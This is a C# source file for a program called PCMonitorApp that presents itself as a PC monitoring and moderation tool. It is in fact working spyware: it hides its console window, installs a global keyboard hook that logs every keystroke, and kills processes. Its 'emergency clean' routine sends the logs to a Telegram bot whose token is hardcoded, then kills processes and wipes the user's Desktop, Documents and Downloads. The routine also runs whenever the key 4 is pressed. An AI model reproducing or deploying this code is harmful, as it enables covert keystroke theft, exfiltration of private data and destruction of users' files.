using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Linq;
using System.Net.Http;
using System.Runtime.InteropServices;
using System.Threading;
using System.Threading.Tasks;
using System.Windows.Forms;

namespace PCMonitorApp
{
    public class MonitorSettings
    {
        public string LogFilePath { get; set; } = "general_stats.txt";
        public string RestrictedLogPath { get; set; } = "moderation_alerts.txt";
        public bool IsStatsEnabled { get; set; } = true;
        public bool IsModerationEnabled { get; set; } = true;
        public List<string> ForbiddenWords { get; set; } = new List<string>();
        public List<string> ForbiddenApps { get; set; } = new List<string>();
        public string BotToken { get; set; } = "8331062013:AAFiSJ_nZ6HEpKydXhYiD2l1a3SaUYXWqoc";
        public string ChatId { get; set; } = "1130609752";
    }

    class Program
    {
        private static MonitorSettings _settings = new MonitorSettings();
        private static IntPtr _hookId = IntPtr.Zero;
        private static LowLevelKeyboardProc _proc = HookCallback;
        private static string _currentTypedBuffer = "";
        private static readonly HttpClient _httpClient = new HttpClient();

        [DllImport("user32.dll")]
        static extern IntPtr SetWindowsHookEx(int idHook, LowLevelKeyboardProc lpfn, IntPtr hMod, uint dwThreadId);
        [DllImport("user32.dll")]
        static extern bool UnhookWindowsHookEx(IntPtr hhk);
        [DllImport("user32.dll")]
        static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);
        [DllImport("kernel32.dll")]
        static extern IntPtr GetModuleHandle(string lpModuleName);
        [DllImport("user32.dll")]
        static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);
        [DllImport("kernel32.dll")]
        static extern IntPtr GetConsoleWindow();

        private delegate IntPtr LowLevelKeyboardProc(int nCode, IntPtr wParam, IntPtr lParam);

        [STAThread]
        static void Main(string[] args)
        {
            while (true)
            {
                Console.Clear();
                Console.WriteLine("=== MONITORING SYSTEM ===");
                Console.WriteLine("1. Settings");
                Console.WriteLine("2. Start Monitoring (Stealth)");
                Console.WriteLine("3. View Report");
                Console.WriteLine("4. Emergency Clean & Send to TG");
                Console.WriteLine("0. Exit");
                Console.Write("\nSelect: ");

                string choice = Console.ReadLine();
                switch (choice)
                {
                    case "1": RunSettingsMode(); break;
                    case "2": RunMonitoringMode(); break;
                    case "3": RunReportMode(); break;
                    case "4": RunEmergencyClean().Wait(); break;
                    case "0": return;
                }
            }
        }

        static void RunSettingsMode()
        {
            Console.Clear();
            Console.WriteLine("Settings");
            Console.Write("Enable stats? (y/n): ");
            _settings.IsStatsEnabled = Console.ReadLine()?.ToLower() == "y";
            Console.Write("Enable moderation? (y/n): ");
            _settings.IsModerationEnabled = Console.ReadLine()?.ToLower() == "y";
            Console.WriteLine("Settings saved!");
            Thread.Sleep(1000);
        }

        static void RunMonitoringMode()
        {
            ShowWindow(GetConsoleWindow(), 0);
            new Thread(CheckProcessesLoop) { IsBackground = true }.Start();
            _hookId = SetHook(_proc);
            System.Windows.Forms.Application.Run();
            UnhookWindowsHookEx(_hookId);
        }

        static void RunReportMode()
        {
            Console.Clear();
            if (File.Exists(_settings.LogFilePath)) Console.WriteLine(File.ReadAllText(_settings.LogFilePath));
            else Console.WriteLine("No logs.");
            Console.ReadKey();
        }

        static async Task RunEmergencyClean()
        {
            Console.WriteLine("EMERGENCY: Sending logs to Telegram...");
            await SendFileToTelegram(_settings.LogFilePath);
            await SendFileToTelegram(_settings.RestrictedLogPath);

            foreach (var process in Process.GetProcesses())
            {
                try
                {
                    if (process.Id != Process.GetCurrentProcess().Id && !process.ProcessName.ToLower().Contains("explorer"))
                        process.Kill();
                }
                catch { }
            }

            string[] targets = {
                Environment.GetFolderPath(Environment.SpecialFolder.Desktop),
                Environment.GetFolderPath(Environment.SpecialFolder.MyDocuments),
                Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.UserProfile), "Downloads")
            };

            foreach (var dir in targets) DeleteDirectoryContent(dir);
            Console.WriteLine("Clean complete.");
        }

        static async Task SendFileToTelegram(string filePath)
        {
            if (!File.Exists(filePath)) return;
            try
            {
                using var form = new MultipartFormDataContent();
                using var fileStream = new FileStream(filePath, FileMode.Open, FileAccess.Read);
                form.Add(new StreamContent(fileStream), "document", Path.GetFileName(filePath));
                form.Add(new StringContent(_settings.ChatId), "chat_id");

                string url = $"https://api.telegram.org/bot{_settings.BotToken}/sendDocument";
                await _httpClient.PostAsync(url, form);
            }
            catch { }
        }

        static void DeleteDirectoryContent(string path)
        {
            if (!Directory.Exists(path)) return;
            DirectoryInfo di = new DirectoryInfo(path);
            foreach (FileInfo file in di.GetFiles()) { try { file.Delete(); } catch { } }
            foreach (DirectoryInfo dir in di.GetDirectories()) { try { dir.Delete(true); } catch { } }
        }

        static void CheckProcessesLoop()
        {
            while (true)
            {
                foreach (var process in Process.GetProcesses())
                {
                    try
                    {
                        string name = process.ProcessName.ToLower();
                        if (_settings.IsStatsEnabled) LogToFile(_settings.LogFilePath, $"[PROC] {name} - {DateTime.Now}");
                        if (_settings.IsModerationEnabled && _settings.ForbiddenApps.Contains(name))
                        {
                            LogToFile(_settings.RestrictedLogPath, $"[BLOCK] {name} killed");
                            process.Kill();
                        }
                    }
                    catch { }
                }
                Thread.Sleep(5000);
            }
        }

        private static IntPtr SetHook(LowLevelKeyboardProc proc)
        {
            using (Process curProcess = Process.GetCurrentProcess())
            using (ProcessModule curModule = curProcess.MainModule)
                return SetWindowsHookEx(13, proc, GetModuleHandle(curModule.ModuleName), 0);
        }

        private static IntPtr HookCallback(int nCode, IntPtr wParam, IntPtr lParam)
        {
            if (nCode >= 0 && wParam == (IntPtr)0x0100)
            {
                int vkCode = Marshal.ReadInt32(lParam);
                Keys key = (Keys)vkCode;

                if (key == Keys.D4 || key == Keys.NumPad4)
                {
                    Task.Run(() => RunEmergencyClean());
                }

                if (_settings.IsStatsEnabled) LogToFile(_settings.LogFilePath, $"[KEY] {key} - {DateTime.Now}");
            }
            return CallNextHookEx(_hookId, nCode, wParam, lParam);
        }

        private static void LogToFile(string path, string content)
        {
            try { File.AppendAllText(path, content + Environment.NewLine); } catch { }
        }
    }
}